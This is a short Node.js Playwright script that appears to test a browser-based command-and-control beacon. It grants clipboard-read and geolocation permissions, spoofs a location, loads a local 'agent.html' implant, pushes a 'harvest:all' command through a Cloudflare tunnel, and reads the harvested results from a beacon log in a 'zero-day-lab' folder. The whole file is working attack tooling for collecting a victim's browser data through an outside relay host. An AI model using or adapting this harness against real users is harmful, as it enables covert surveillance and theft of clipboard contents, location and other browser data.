const { webkit } = require('playwright');
const fs = require('fs');
(async()=>{
  const b = await webkit.launch();
  const ctx = await b.newContext();
  try{ await ctx.grantPermissions(['geolocation','clipboard-read']); }catch(e){}
  try{ await ctx.setGeolocation({latitude:31.9038,longitude:35.2044,accuracy:5}); }catch(e){}
  const p = await ctx.newPage();
  const errs=[]; p.on('pageerror',e=>errs.push(String(e)));
  await p.goto('http://127.0.0.1:8000/agent.html');
  await p.waitForFunction(()=>window.__agent&&window.__agent.ready);
  const sid = await p.evaluate(()=>window.__agent.sid);
  const TUN='https://cabinets-voluntary-characteristic-hub.trycloudflare.com';
  await fetch(TUN+'/push',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({sid,cmd:'harvest:all'})});
  await p.waitForTimeout(20000);
  const lines=fs.readFileSync('../zero-day-lab/reports/beacon_log.jsonl','utf8').trim().split('\n');
  const res=lines.map(l=>{try{return JSON.parse(l).json}catch(e){return null}}).filter(j=>j&&j.cmd==='harvest:all').slice(-1);
  console.log('HARVEST =>', JSON.stringify(res[0]&&res[0].result,null,1));
  console.log('ERRS:',JSON.stringify(errs));
  await p.screenshot({path:'harvest_result.png',fullPage:true});
  await b.close();
})().catch(e=>{console.error('FATAL',e);process.exit(1)});
